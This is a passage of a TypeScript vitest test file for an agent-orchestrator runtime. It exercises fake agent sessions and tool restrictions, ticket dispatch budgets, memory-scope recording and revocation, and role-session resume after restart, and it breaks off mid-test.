import { Context } from '@deepseek-ai/cordis'
import { bindScopeParent } from '@deepseek-ai/dsh-scope'
import { mkdtempSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { DatabaseSync } from 'node:sqlite'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, expectTypeOf, it, vi } from 'vitest'
import type { UserMessage } from '@deepseek-ai/dsh-llm'
import { renderPrompt } from '@deepseek-ai/dsh-system-prompt'
import { Runtime } from '../src/app/runtime.ts'
import { ALLOWED_LOCAL_TOOLS, assertLocalToolSurface } from '../src/app/sessions.ts'
import { jobRegistry } from './fixtures/host.ts'
import { fakeSandboxPolicy } from './fixtures/worker-permissions.ts'
import { evalsHealth } from '../src/app/views/overview.ts'
import { currentWorkerSessionId, mandateInstructions } from '../src/executor/dsh.ts'
import { reference, testMachine } from './fixtures/deployment.ts'
import type { Machine } from '../src/deployment.ts'
import { SCHEMA_VERSION, Store } from '../src/app/store.ts'
import { TextCache } from '../src/app/cache.ts'
import { KV } from '../src/kv.ts'
import { SettingsSchema, policyVersion, type SettingsOrigin } from '../src/policy.ts'
import { readFileSync, readdirSync, writeFileSync } from 'node:fs'
import { feishuKind } from '../src/sources/feishu.ts'
import { githubKind, pollRound } from '../src/sources/github.ts'
import { CliError, Commands } from '../src/infra/commands.ts'
import { executionRefOf, UserError, key, runningAssignment, said, threadKey, waitsForPerson, type Trigger, type Ticket } from '../src/core/index.ts'
import { feishuTrigger } from '../src/sources/feishu.ts'
import { feishuChannel } from '../src/sources/feishu-trigger.ts'
import { commentTrigger, githubChannel } from '../src/sources/github-trigger.ts'
import { IM_WORDS } from '../src/infra/text.ts'
import { observePull, pullOf } from '../src/sources/github-pull.ts'
import { credentialHelper, workerGitConfig } from '../src/infra/environment.ts'
import { policyHistory } from '../src/app/settings-history.ts'
import { overview } from '../src/app/views/overview.ts'
import { preview, readable } from '../src/app/views/text.ts'
import { decisionList, search, threadDetail, threadList } from '../src/app/views/threads.ts'
import { executorLoad, ticketDetail, ticketList } from '../src/app/views/tickets.ts'

let runtime: Runtime
const viewsOf = (value: Runtime) => ({ store: value.store, sources: value.sources, links: value.links() })
const overviewOf = (value: Runtime) => overview(viewsOf(value), value.health, policyVersion(value.store.settings()), executorLoad(value.store, value.executor.activeCount()), value.setupProblem ?? value.feishuProblem)
let directory: string
let controller: { create: ReturnType<typeof vi.fn>; selectModel: ReturnType<typeof vi.fn>; resolveAgent: ReturnType<typeof vi.fn>; rename: ReturnType<typeof vi.fn>; prompt: ReturnType<typeof vi.fn>; inspect: ReturnType<typeof vi.fn> }
type RegisteredTool = { name: string; output: { render: (args: unknown, result: unknown) => unknown }; execute: (args: unknown, execution: { signal: AbortSignal }) => Promise<unknown> }
let tools: Map<string, Map<string, RegisteredTool>>
type Section = { name: string; text: (context: { signal?: AbortSignal }) => string; interpolate?: boolean }
let sections: Map<string, Section>
type Guard = (execution?: { name: string; arguments: unknown }) => string | undefined
let guards: Map<string, Guard>
let restricts: Map<string, unknown[]>
type HttpHandler = (req: unknown, res: unknown) => Promise<void>
let http: HttpHandler
async function api(method: string, path: string): Promise<{ status: number; body: unknown }> {
    let status = 0, text = ''
    const req = { method, url: `/orchestrator/api/${path}`, headers: { host: '127.0.0.1:3082', 'x-orchestrator-request': '1' } }
    await http(req, { writeHead: (code: number) => { status = code }, end: (data: string) => { text = data } })
    return { status, body: JSON.parse(text) }
}
let agents: Map<string, { id: string; status: string; inbox: { nextTurn: UserMessage[]; nextStep: UserMessage[] }; cancel: ReturnType<typeof vi.fn>; inject: ReturnType<typeof vi.fn> }>
const runTool = async (sessionId: string, name: string, args: unknown) => {
    const tool = tools.get(sessionId)?.get(name)
    if (!tool) throw new Error(`Tool ${name} is not registered for ${sessionId}`)
    const output = await tool.execute(args, { signal: new AbortController().signal })
    expect(JSON.parse(JSON.stringify(output))).toStrictEqual(output)
    await runtime.idle()
    return output as Record<string, unknown>
}
/** The former free-form send tools must not exist in any role's scope-local registry. */
function expectLegacyReplyToolsAbsent(...sessionIds: string[]): void {
    for (const sessionId of sessionIds) {
        const local = tools.get(sessionId)
        expect(local, sessionId).toBeDefined()
        expect([...local!.keys()]).not.toContain('orchestrator_reply')
        expect([...local!.keys()]).not.toContain('orchestrator_ack')
    }
}
/** Test-only access to the Engine's internal Outbox path; this is not registered as a model-facing tool. */
async function engineReply(request: Parameters<Runtime['engine']['reply']>[0]) {
    const reply = runtime.engine.reply(request)
    await runtime.sendReplies()
    return { ...reply, status: runtime.store.replyStatus(reply.id) ?? reply.status }
}
function subscribe(ticketId: string, ref: { source: string; id: string }): void {
    const key = threadKey(ref)
    const thread = runtime.store.threads.get(key) ?? { key, ref, createdAt: '', subscriptions: [], correlated: [], pending: [], meta: {} }
    runtime.store.threads.save({ ...thread, subscriptions: [...new Set([...thread.subscriptions, ticketId])] })
}
async function receive(trigger: Trigger, target = runtime) {
    const result = target.receive(trigger)
    await target.idle()
    return result
}
let services: Record<string, unknown>
/** DSH's job registry the Runtime's Executor reads its workers' shell jobs from. */
let jobs: ReturnType<typeof jobRegistry>
/** What worker commands of the startup checks print, by argv; an Error makes the command fail with its message. */
let answers: Record<string, string | Error>
/** Stand-in CLIs on disk, since setup finds executables before it runs them: the agent's, the merge account's and the Feishu bot's. */
const AGENT = () => join(directory, 'agent-gh')
const OTHER = () => join(directory, 'other-gh')
const BOT = () => join(directory, 'lark-bot')
const HELPERS = 'git config -z --show-origin --get-all credential.https://github.com.helper'
const SCOPED = 'git config -z --show-scope --get-regexp ^(credential\\..*|http\\..*extraheader)$'
const subprocess = {
    spawn: vi.fn((spec: { argv: readonly string[] }) => {
        // Strip leading `env` and `KEY=VALUE` arguments before looking up the command response.
        const argv = [...spec.argv]
        while (argv[0] === 'env' || /^[A-Z_]+=/.test(argv[0] ?? '')) argv.shift()
        const answer = answers[argv.join(' ')] ?? ''
        const reader = (text: string) => ({ readFrom: () => ({ text, nextOffset: text.length, lossy: false }) })
        return { done: Promise.resolve({ exitCode: answer instanceof Error ? 1 : 0, signal: null }), collected: { stdout: reader(answer instanceof Error ? '' : answer), stderr: reader(answer instanceof Error ? answer.message : '') } }
    })
}
/** Source account overrides for test setup; `feishu: null` disables the Feishu source. */
interface Accounts { github?: Record<string, unknown>; feishu?: Record<string, unknown> | null }
function seed(store: Store, accounts: Accounts = {}): void {
    const settings = store.settings()
    const { feishu: _feishu, ...others } = settings.sources
    const feishu = accounts.feishu === null ? undefined : { ...settings.sources.feishu?.config, cli: BOT(), ...accounts.feishu }
    store.saveSettings(SettingsSchema.parse({ ...settings, sources: { ...others, github: { enabled: true, config: { repository: 'acme/widgets', cli: AGENT(), ...accounts.github } }, ...feishu ? { feishu: { enabled: true, config: feishu } } : {} } }))
}
let restarts: ReturnType<typeof vi.fn<() => void>>
async function restart(machine: Partial<Machine> = {}, accounts: Accounts = {}): Promise<Runtime> {
    await runtime.stop()
    const store = new Store(join(directory, 'orchestrator.sqlite')); seed(store, accounts); store.close()
    const ctx = new Context()
    for (const [name, service] of Object.entries(services)) ctx.reflect.provide(name, service)
    runtime = new Runtime(ctx, testMachine({ stateDir: directory, ...machine }), restarts)
    return runtime
}
let deliveries: ReturnType<typeof vi.fn<(request: { sessionId: string; mode: 'queue' | 'steer'; id: string; text: string }) => void>>
const relays = (sessionId: string) => deliveries.mock.calls.map(([call]) => call).filter(call => call.sessionId === sessionId).map(call => {
    try { return JSON.parse(call.text) as Record<string, unknown> } catch { return { text: call.text } as Record<string, unknown> }
})
const MEMBER = 'ou_alice'
const CHAT = 'oc_team'
function feishu(id: string, text: string, overrides: Record<string, unknown> = {}): Trigger {
    return feishuTrigger({ message_id: `om_${id}`, chat_id: CHAT, chat_type: 'group', sender_id: MEMBER, sender_type: 'user', content: text, create_time: String(Date.parse('2026-09-09T00:00:00Z') + Number(id.replace(/\D/g, '') || 0) * 1000), mentions: [{ id: 'ou_bot' }], ...overrides }, 'ou_bot', 'cli_bot')!
}
const worktreeName = 'fix-regression'
/** Route one decision with the main Session's orchestrator_route, answering its result; a refused one throws its reason. */
async function route(item: Record<string, unknown>): Promise<Record<string, unknown>> {
    const { results } = await runTool(runtime.masterId, 'orchestrator_route', { decisions: [item] }) as { results: Record<string, unknown>[] }
    if (results[0]!.refused) throw new Error(String(results[0]!.refused))
    return results[0]!
}
async function acceptedTicket(trigger = feishu('1', '@bot 修一下回归')) {
    await receive(trigger)
    expect(relays(runtime.masterId).some(item => item.trigger_id === trigger.id)).toBe(true)
    const result = await route({
        kind: 'accept', trigger_id: trigger.id, title: '修复回归',
        worktree_name: worktreeName
    })
    const ticket = runtime.store.tickets.get((result.ticket as { ticket_id: string }).ticket_id)!
    return { trigger, ticket, sessionId: currentWorkerSessionId(ticket)!, worker: (value: typeof ticket) => currentWorkerSessionId(value)! }
}
beforeEach(async () => {
    directory = mkdtempSync(join(tmpdir(), 'orchestrator-runtime-'))
    vi.spyOn(Commands.prototype, 'gh').mockImplementation(async args => args[1] === 'user' ? { login: 'agent-bot' } : args[1]?.includes('/pulls/') ? { state: 'open', user: { login: 'agent-bot' }, html_url: 'https://github.com/acme/widgets/pull/' + args[1].split('/').at(-1), head: { ref: `agent/${String(runtime.store.tickets.list()[0]?.execution?.name)}`, sha: 'head-1', repo: { full_name: 'acme/widgets' } } } : { default_branch: 'master', permissions: { push: true } })
    vi.spyOn(Commands.prototype, 'lark').mockResolvedValue({ users: [{ member_id: MEMBER, name: 'Alice' }], has_more: false })
    vi.spyOn(Commands.prototype, 'git').mockResolvedValue('')
    vi.spyOn(Commands.prototype, 'run').mockResolvedValue('{"ok":true,"data":{}}')
    restarts = vi.fn()
    answers = {
        [`git -C ${directory} rev-parse --show-toplevel`]: `${directory}\n`,
        [`git -C ${directory} remote get-url --push origin`]: 'https://github.com/acme/widgets.git\n',
        [`${AGENT()} api user`]: '{"login":"agent-bot","id":7}', [`${AGENT()} api repos/acme/widgets --jq {name: .full_name, push: .permissions.push}`]: '{"name":"acme/widgets","push":true}\n',
        [`${OTHER()} api user`]: '{"login":"agent-bot","id":7}', [`${OTHER()} api repos/acme/widgets --jq {name: .full_name, push: .permissions.push}`]: '{"name":"acme/widgets","push":true}\n',
        [`${BOT()} auth status`]: JSON.stringify({ appId: 'cli_bot', brand: 'feishu', identities: { bot: { status: 'ready' } } }),
        [`${BOT()} config strict-mode`]: 'strict-mode: bot (source: profile)',
        [`${BOT()} api GET /open-apis/bot/v3/info --as bot --format ndjson`]: '{"bot":{"open_id":"ou_bot"},"code":0,"msg":"ok"}',
        [HELPERS]: `file:${workerGitConfig(directory)}\0${credentialHelper(AGENT())}\0`,
        [SCOPED]: `global\0credential.helper\n\0global\0credential.https://github.com.helper\n${credentialHelper(AGENT())}\0`,
    }
    const ctx = new Context()
    agents = new Map()
    tools = new Map()
    sections = new Map()
    guards = new Map()
    restricts = new Map()
    deliveries = vi.fn()
    // Builds one fake Session without publishing it, so `agents.create` can run `setup` before it resolves (RC2 order).
    const buildSession = (sessionId: string, agentPreset?: string, cwd?: string) => {
        const agentCtx = new Context()
        const preset = {}
        const inherited = ['bash', 'read', 'read_image', 'skill', 'job_output', 'job_list', 'job_kill', 'grep', 'web_search',
            'ask_user_question', 'plugin_manager', 'schedule_create', 'create_goal', 'session_create', 'session_send_message', 'feishu_doc_edit',
            'subagent', 'list_subagent_models', 'send_message', 'interrupt_agent']
        const sessionTools = new Map<string, RegisteredTool>()
        tools.set(sessionId, sessionTools)
        agentCtx.reflect.provide('tools', {
            register: (tool: RegisteredTool) => {
                sessionTools.set(tool.name,
                    tool); return () => sessionTools.delete(tool.name)
            },
            // Preset tools, including the delegation and job tools, are inherited and may be named by restrict.
            get: (name: string, scope?: object) => {
                const own = scope === agents.get(sessionId)
                return (scope === preset || own) && inherited.includes(name) ? { name } : undefined
            },
            restrict: vi.fn((rule: { allow: string[] }) => {
                // Role sessions (role-*) legally carry the MyFish task/brain surfaces; list the exact tools instead of
                // allowing every `orchestrator_*` name, so a restriction naming another orchestrator tool still fails.
                const roleTools = new Set(['brain_decide', 'orchestrator_read', 'orchestrator_thread_unrelated',
                    'orchestrator_thread_follow', 'orchestrator_trigger_handback', 'orchestrator_report'])
                const known = (name: string) => inherited.includes(name)
                    || (sessionId.startsWith('role-') && roleTools.has(name))
                if (rule.allow.some(name => !known(name))) throw new Error('Restriction names a non-inherited tool')
                restricts.set(sessionId, [...restricts.get(sessionId) ?? [], rule]); return () => { }
            }),
            guard: vi.fn((check: Guard) => { guards.set(sessionId, check); return () => { } })
        })
        agentCtx.reflect.provide('skills', { register: () => () => { } })
        agentCtx.reflect.provide('systemPrompt', { section: (spec: Section) => { sections.set(sessionId, spec); return () => { } } })
        const inbox = {
            nextTurn: [] as UserMessage[], nextStep: [] as UserMessage[],
            // A pending message taken out, as DSH's inbox does by its id.
            remove: (id: string) => [inbox.nextTurn, inbox.nextStep].some(list => {
                const at = list.findIndex(message => message.id === id)
                if (at < 0) return false
                list.splice(at, 1)
                return true
            })
        }
        const modelEvents: { type: string; data: unknown }[] = []
        const deliver = (mode: 'queue' | 'steer') => vi.fn((message: UserMessage) => {
            inbox[mode === 'queue' ? 'nextTurn' : 'nextStep'].push(message)
            deliveries({ sessionId, mode, id: message.id, text: message.content.map(block => block.type === 'text' ? block.text : '').join('') })
            agents.get(sessionId)!.status = 'running'
        })
        const agent = { id: sessionId, ctx: agentCtx, inbox, followup: deliver('queue'), steer: deliver('steer'), status: 'idle', inject: vi.fn(), session: { id: sessionId, header: { agentPreset, ...(cwd === undefined ? {} : { cwd }) }, snapshotEvents: () => modelEvents, requestHeader: () => undefined, append: vi.fn((type: string, data: unknown) => { modelEvents.push({ type, data }) }) }, cancel: vi.fn(), whenIdle: async () => { } }
        return { agent, preset }
    }
    controller = {
        create: vi.fn(async ({ sessionId, agentPreset }) => {
            if (agents.has(sessionId)) return
            const built = buildSession(sessionId, agentPreset)
            agents.set(sessionId, built.agent as never)
            bindScopeParent(built.agent, built.preset)
        }),
        selectModel: vi.fn(async () => { }), resolveAgent: vi.fn(async id => agents.has(id) ? { agent: agents.get(id) } : { error: { code: 'session/not-found' } }), rename: vi.fn(async () => { }),
        prompt: vi.fn(() => { throw new Error('Plugin delivery must not use user RPC') }),
        inspect: vi.fn(async () => ({ events: [] })),
    }
        // R2 §8.2 contract change: production `Sessions.ensure` only creates through `ctx.agents.create({setup})`, so the fake
        // implements that API instead of relying on the removed controller fallback. Setup completes before publish, as RC2 does.
        ; (agents as unknown as { create: unknown }).create = vi.fn(async ({ sessionId, meta, setup }: {
            sessionId: string; meta?: { agentPreset?: string; cwd?: string }; setup: (agentCtx: Context, agent: unknown) => Promise<void>
        }) => {
            const built = buildSession(sessionId, meta?.agentPreset, meta?.cwd)
            await setup(built.agent.ctx, built.agent)
            agents.set(sessionId, built.agent as never)
            bindScopeParent(built.agent, built.preset)
            return { agent: built.agent, dispose: vi.fn(async () => { }) }
        })
        // The production resume fallback (runtime.ts roleHost): after a host restart the persisted role Session already
        // exists and `create` refuses a second one, so the same setup composition is resumed by id instead.
        ; (agents as unknown as { resume: unknown }).resume = vi.fn(async ({ resumeSessionId, setup }: {
            resumeSessionId: string; agentOptions?: unknown; setup: (agentCtx: Context, agent: unknown) => Promise<void>
        }) => {
            const built = buildSession(resumeSessionId)
            await setup(built.agent.ctx, built.agent)
            agents.set(resumeSessionId, built.agent as never)
            bindScopeParent(built.agent, built.preset)
            return { agent: built.agent, dispose: vi.fn(async () => { }) }
        })
    jobs = jobRegistry()
    services = {
        agents, llm: { resolveCallConfig: vi.fn(async value => value) }, sandboxPolicy: fakeSandboxPolicy(),
        agentDefaultModel: { currentSelection: () => ({ provider: 'host-provider', model: 'host-model' }) },
        // R5 §5: every management route requires the authenticated owner Peer; the simulated host supplies a fixed local owner.
        connection: { admit: () => ({ peer: { id: 'owner-peer', principal: { kind: 'owner' } } }) },
        sessionController: controller, sessionPersistence: { flush: vi.fn(async () => { }), open: vi.fn(async () => ({ read: async () => ({ events: [] }), [Symbol.asyncDispose]: async () => { } })) }, workspaceRegistry: { create: async (cwd: string) => ({ id: cwd }) }, permissionPresets: { set: () => { } }, subprocess, webServer: { host: '127.0.0.1', port: 3082, register: (route: { handler: HttpHandler }) => { http = route.handler; return () => { } } }, jobs: jobs.service
    }
    for (const [name, service] of Object.entries(services)) ctx.reflect.provide(name, service)
    for (const cli of [AGENT(), OTHER(), BOT()]) writeFileSync(cli, '#!/bin/sh\n', { mode: 0o755 })
    const store = new Store(join(directory, 'orchestrator.sqlite')); seed(store); store.close()
    runtime = new Runtime(ctx, testMachine({ stateDir: directory }), restarts)
    await runtime.ready
    // Source kinds are normally registered by plugins that are not loaded in unit tests.
    runtime.sources.register(feishuKind); runtime.sources.register(githubKind)
    runtime.store.saveSettings({ ...runtime.store.settings(), policy: { ...runtime.store.settings().policy, sources: { feishu: { allowed: [{ id: MEMBER, name: 'Alice' }], syncChat: CHAT }, github: { allowed: [{ id: 'alice' }] } } }, eval: { ...runtime.store.settings().eval, mode: 'auto' }, sources: { github: { enabled: true, config: { repository: 'acme/widgets', cli: AGENT() } }, feishu: { enabled: true, config: { cli: BOT(), chats: [{ chatId: CHAT, listen: 'all' }], directMessages: true } } } })
    deliveries.mockClear()
})
afterEach(async () => { expect(controller.prompt).not.toHaveBeenCalled(); await runtime?.stop(); vi.restoreAllMocks(); rmSync(directory, { recursive: true, force: true }) })

it('reserves a direct QQ report dispatch and persists only bounded task refusal facts', () => {
    const id = 'task-direct-budget-trace'
    const at = '2026-11-21T14:27:30.000Z'
    const trigger: Trigger = {
        id: 'qq:v1:90000:private:10001:task-trace', source: 'qq', threads: [{ source: 'qq', id: '10001' }],
        actor: { source: 'qq', id: '10001' }, human: true, addressed: 'direct', at, text: 'Generate a Markdown file',
        channel: { source: 'qq', thread: '10001', address: { kind: 'private', conversation_id: '10001' } }, meta: {}
    }
    runtime.store.triggers.save(trigger)
    const ticket: Ticket = {
        id, title: 'Task trace test', decisionId: 'decision-1',
        mandate: {
            strength: 'explicit', policyVersion: 'p1', basis: { via: 'addressed', addressed: 'direct' },
            actor: { source: 'qq', id: '10001' }, scope: 'qq:private:10001'
        },
        channels: [trigger.channel!], assignments: [{ id: 'assignment-1', state: 'running', createdAt: at, startedAt: at, mode: 'direct' }],
        inputs: [], undelivered: [], createdAt: at, updatedAt: at, origin: { triggerId: trigger.id, triggerIds: [trigger.id] }, ledgerRevision: 1
    }
    runtime.store.tickets.save(ticket)
    const internal = runtime as unknown as {
        reserveDispatch(id: string, toolName: string): boolean | string
        traceTaskRefusal(id: string, tool: string, reason: string): void
        enqueueTaskExecution(id: string, recoveryNote?: string): void
    }
    expect(internal.reserveDispatch(`task:${id}`, 'orchestrator_read')).toBe(true)
    expect(internal.reserveDispatch(`task:${id}`, 'orchestrator_read')).toBe('TASK_REPORT_SLOT_RESERVED')
    internal.traceTaskRefusal(`task:${id}`, 'orchestrator_read', 'TASK_REPORT_SLOT_RESERVED')
    expect(runtime.store.tickets.get(id)!.taskBudget?.dispatches).toBe(1)
    expect(internal.reserveDispatch(`task:${id}`, 'orchestrator_report')).toBe(true)
    expect(runtime.store.tickets.get(id)!.taskBudget?.dispatches).toBe(2)
    internal.enqueueTaskExecution(id, 'host restarted')
    const lastTaskTraceKey = runtime.store.keys(`myfish:task:trace:${id}:`).at(-1)!
    expect(runtime.store.get(lastTaskTraceKey)).toMatchObject({ phase: 'round-skipped-budget-exhausted', dispatches: 2, max_dispatches: 2 })
    const traceKey = runtime.store.keys(`myfish:task:trace:${id}:`).find(key => runtime.store.get<Record<string, unknown>>(key)?.phase === 'tool-refused')!
    expect(runtime.store.get(traceKey)).toMatchObject({
        ticket_id: id, assignment_id: 'assignment-1', phase: 'tool-refused',
        tool: 'orchestrator_read', code: 'TASK_REPORT_SLOT_RESERVED', dispatches: 1, max_dispatches: 2
    })
    expect(JSON.stringify(runtime.store.get(traceKey))).not.toContain('Generate a Markdown file')
})

const directTicketTrigger = (triggerId: string, text: string): Trigger => ({
    id: triggerId, source: 'qq', threads: [{ source: 'qq', id: '10001' }],
    actor: { source: 'qq', id: '10001' }, human: true, addressed: 'direct', at: '2026-11-22T08:00:00.000Z', text,
    channel: { source: 'qq', thread: '10001', address: { kind: 'private', conversation_id: '10001' } }, meta: {}
})

const saveDirectTicket = (id: string, trigger: Trigger, overrides: Partial<Ticket> = {}): Ticket => {
    const at = '2026-11-22T08:00:00.000Z'
    const ticket: Ticket = {
        id, title: 'Direct budget test', decisionId: 'decision-budget',
        mandate: { strength: 'explicit', policyVersion: 'p1', basis: { via: 'addressed', addressed: 'direct' },
            actor: { source: 'qq', id: '10001' }, scope: 'qq:private:10001' },
        channels: [trigger.channel!], assignments: [{ id: 'assignment-budget', state: 'running', createdAt: at, startedAt: at, mode: 'direct' }],
        inputs: [], undelivered: [], createdAt: at, updatedAt: at, origin: { triggerId: trigger.id, triggerIds: [trigger.id] }, ledgerRevision: 1,
        ...overrides,
    }
    runtime.store.tickets.save(ticket)
    return ticket
}

const taskPhases = (id: string) => runtime.store.keys(`myfish:task:trace:${id}:`)
    .map(key => runtime.store.get<Record<string, unknown>>(key)?.phase as string | undefined)

it('ends a direct ticket deterministically when its budget is exhausted without a report — restart recovery never leaves it open', () => {
    const id = 'task-budget-exhausted-terminal'
    runtime.store.triggers.save(directTicketTrigger(`qq:v1:90000:private:10001:${id}`, 'Generate a Markdown file'))
    // The R4 real run's stuck-ticket shape: every dispatch spent, no report recorded, and the round dead (a restart).
    saveDirectTicket(id, runtime.store.triggers.get(`qq:v1:90000:private:10001:${id}`)!, { taskBudget: { dispatches: 2, toolMs: 50 } })
    const enqueue = vi.spyOn(runtime.effects, 'enqueue')
    const internal = runtime as unknown as { enqueueTaskExecution(id: string, recoveryNote?: string): void }
    internal.enqueueTaskExecution(id, 'The host restarted during this direct execution round.')
    // The deterministic terminal: the ledger records the give-up (never a fabricated Report), the Assignment ends with it,
    // and the mechanical status-only fallback is enqueued — the same facts a human-visible notice carries.
    expect(runtime.store.tickets.get(id)!.ended).toMatchObject({ by: 'executor', outcome: 'dropped', reason: 'dispatch budget exhausted without a report' })
    expect(runtime.store.tickets.get(id)!.assignments[0]!.state).toBe('ended')
    expect(enqueue).toHaveBeenCalledWith('artifact_publish', `artifact-status:${id}`, { ticketId: id, mode: 'status_only', reason: 'dropped' })
    const phases = taskPhases(id)
    expect(phases).toContain('round-skipped-budget-exhausted')
    // No model round is reopened for the dead budget.
    expect(phases).not.toContain('round-queued')
    enqueue.mockRestore()
})

it('ends a direct ticket when its round idles with the budget spent and still no report', async () => {
    const id = 'task-round-idle-exhausted'
    const triggerId = `qq:v1:90000:private:10001:${id}`
    runtime.store.triggers.save(directTicketTrigger(triggerId, 'Generate a Markdown file'))
    // One of two dispatches already spent; the round below spends the last slot on a non-report that fails after its
    // reservation (simulated by the fake round's budget bump) and then idles with no report.
    saveDirectTicket(id, runtime.store.triggers.get(triggerId)!, { taskBudget: { dispatches: 1, toolMs: 10 } })
    runtime.setCoreSource(() => ({
        revision: 'stub-core',
        snapshot: () => ({ revision: "core-r1", personaRevision: "p1", diaryRevision: "d1", moodRevision: "m1", moodAsOf: null, audience: "owner_private", diary: [], sections: [] }),
        management: { parse: () => ({ ok: false as const, code: 'NOT_A_COMMAND' }), execute: async () => ({ ok: false as const, code: 'NOT_A_COMMAND' }) }
    }))
    const agentsFake = agents as unknown as { create: { getMockImplementation(): (args: unknown) => unknown; mockImplementation(fn: unknown): void } }
    const realCreate = agentsFake.create.getMockImplementation()!
    agentsFake.create.mockImplementation(async (rawArgs: unknown) => {
        const args = rawArgs as { sessionId: string; meta?: { agentPreset?: string; cwd?: string }; setup: (agentCtx: Context, agent: unknown) => Promise<void> }
        const result = await realCreate(args)
        // The round's fake model burns the last dispatch and never reports: whenIdle runs with the budget exhausted.
        const roundAgent = agents.get(args.sessionId) as unknown as { whenIdle: () => Promise<void> }
        roundAgent.whenIdle = async () => {
            const ticket = runtime.store.tickets.get(id)
            if (ticket !== undefined && ticket.taskBudget?.dispatches === 1) {
                runtime.store.tickets.save({ ...ticket, taskBudget: { dispatches: 2, toolMs: 30 } })
            }
        }
        return result
    })
    const internal = runtime as unknown as { enqueueTaskExecution(id: string, recoveryNote?: string): void }
    internal.enqueueTaskExecution(id)
    await vi.waitFor(() => expect(runtime.store.tickets.get(id)!.ended).toBeDefined())
    expect(runtime.store.tickets.get(id)!.ended).toMatchObject({ by: 'executor', outcome: 'dropped' })
    expect(taskPhases(id)).toEqual(expect.arrayContaining(['round-queued', 'round-idle-no-report', 'round-terminal-budget-exhausted']))
    agentsFake.create.mockImplementation(realCreate)
})

it('records a closed per-session memory scope before a role agent opens', () => {
    const internals = runtime as unknown as {
        recordMemoryScope(sessionId: string, input: { logicalSessionId: string; audience: 'group' | 'private' | 'task'; groupId?: string | null }): void
        memoryAuthority: { memoryScopeOfSession(sessionId: string): unknown }
    }
    internals.recordMemoryScope('scope-group', { logicalSessionId: 'brain:group:20001', audience: 'group', groupId: '20001' })
    internals.recordMemoryScope('scope-private', { logicalSessionId: 'dialogue:private:10001', audience: 'private' })
    internals.recordMemoryScope('scope-task', { logicalSessionId: 'task:t-1', audience: 'task' })
    internals.recordMemoryScope('scope-bad', { logicalSessionId: 'brain:group:bad/id', audience: 'group', groupId: 'bad/id' })
    expect(internals.memoryAuthority.memoryScopeOfSession('scope-group')).toEqual({
      kind: 'scoped', allow_self: false, peer_ids: ['qq-group-20001'], allow_read: true, allow_capture: false,
    })
    expect(internals.memoryAuthority.memoryScopeOfSession('scope-private')).toEqual({
      kind: 'scoped', allow_self: true, peer_ids: [], allow_read: false, allow_capture: true,
    })
    expect(internals.memoryAuthority.memoryScopeOfSession('scope-task')).toEqual({ kind: 'none' })
    expect(internals.memoryAuthority.memoryScopeOfSession('scope-bad')).toEqual({ kind: 'none' })
    expect(internals.memoryAuthority.memoryScopeOfSession('scope-unknown')).toBeNull()
})

it('persists a group memory scope across a Runtime restart', async () => {
    const internals = runtime as unknown as {
        recordMemoryScope(sessionId: string, input: { logicalSessionId: string; audience: 'group'; groupId: string }): void
    }
    internals.recordMemoryScope('scope-restart', { logicalSessionId: 'brain:group:28888', audience: 'group', groupId: '28888' })
    const next = await restart()
    const authority = (next as unknown as { memoryAuthority: { memoryScopeOfSession(sessionId: string): unknown } }).memoryAuthority
    expect(authority.memoryScopeOfSession('scope-restart')).toEqual({
      kind: 'scoped', allow_self: false, peer_ids: ['qq-group-28888'], allow_read: true, allow_capture: false,
    })
})

it('turns a revoked group memory scope into none without resurrecting it', () => {
    const internals = runtime as unknown as {
        recordMemoryScope(sessionId: string, input: { logicalSessionId: string; audience: 'group'; groupId: string }): void
        memoryAuthority: { memoryScopeOfSession(sessionId: string): unknown }
        admission: { deny(scope: string, reason: string): unknown }
    }
    internals.recordMemoryScope('scope-revoked', { logicalSessionId: 'brain:group:29999', audience: 'group', groupId: '29999' })
    expect(internals.memoryAuthority.memoryScopeOfSession('scope-revoked')).toEqual({
      kind: 'scoped', allow_self: false, peer_ids: ['qq-group-29999'], allow_read: true, allow_capture: false,
    })
    internals.admission.deny('qq:group:29999', 'revoked in test')
    expect(internals.memoryAuthority.memoryScopeOfSession('scope-revoked')).toEqual({ kind: 'none' })
})

it('turns a revoked private memory scope into none after the owner leaves the trusted policy', () => {
    const internals = runtime as unknown as {
        recordMemoryScope(sessionId: string, input: { logicalSessionId: string; audience: 'private' }): void
        memoryAuthority: { memoryScopeOfSession(sessionId: string): unknown }
        admission: { deny(scope: string, reason: string): unknown }
    }
    runtime.setChannelPolicySource(() => ({ owner_ids: ['10001'], allowed_groups: ['20001'] }))
    runtime.observeChannelPolicy()
    internals.recordMemoryScope('scope-private-revoked', { logicalSessionId: 'dialogue:private:10001', audience: 'private' })
    expect(internals.memoryAuthority.memoryScopeOfSession('scope-private-revoked')).toEqual({
      kind: 'scoped', allow_self: true, peer_ids: [], allow_read: false, allow_capture: true,
    })
    // Brain private sessions use the same parser/scope id, so the same admission deny closes them too.
    internals.recordMemoryScope('scope-brain-private', { logicalSessionId: 'brain:private:10002', audience: 'private' })
    expect(internals.memoryAuthority.memoryScopeOfSession('scope-brain-private')).toEqual({
      kind: 'scoped', allow_self: true, peer_ids: [], allow_read: true, allow_capture: false,
    })
    internals.admission.deny('qq:private:10002', 'revoked in test')
    expect(internals.memoryAuthority.memoryScopeOfSession('scope-brain-private')).toEqual({ kind: 'none' })
    runtime.setChannelPolicySource(() => ({ owner_ids: [], allowed_groups: ['20001'] }))
    const result = runtime.observeChannelPolicy()
    expect(result.revoked).toContain('qq:private:10001')
    expect(internals.memoryAuthority.memoryScopeOfSession('scope-private-revoked')).toEqual({ kind: 'none' })
})

it('resumes an existing role session after a restart instead of failing on SessionAlreadyExistsError', async () => {
    const logical = 'brain:restart-resume'
    runtime.setCoreSource(() => ({
        revision: 'stub-core',
        snapshot: () => ({ revision: "core-r1", personaRevision: "p1", diaryRevision: "d1", moodRevision: "m1", moodAsOf: null, audience: "owner_private", diary: [], sections: [] }),
        management: { parse: () => ({ ok: false as const, code: 'NOT_A_COMMAND' }), execute: async () => ({ ok: false as const, code: 'NOT_A_COMMAND' }) }
    }))
    const agentsFake = agents as unknown as { create: unknown; resume: unknown }
    const realCreate = agentsFake.create
    // The RC2 registry refuses a second create for a persisted Session id (the R4 real run's silent `none` route).
    agentsFake.create = vi.fn(async () => {
        const error = new Error('session already exists')
        ;(error as { name?: string }).name = 'SessionAlreadyExistsError'
        throw error
    })
    const handle = await (runtime as unknown as { roleSessions: { open(input: Record<string, unknown>): Promise<{ agentSessionId: string }> } })
        .roleSessions.open({
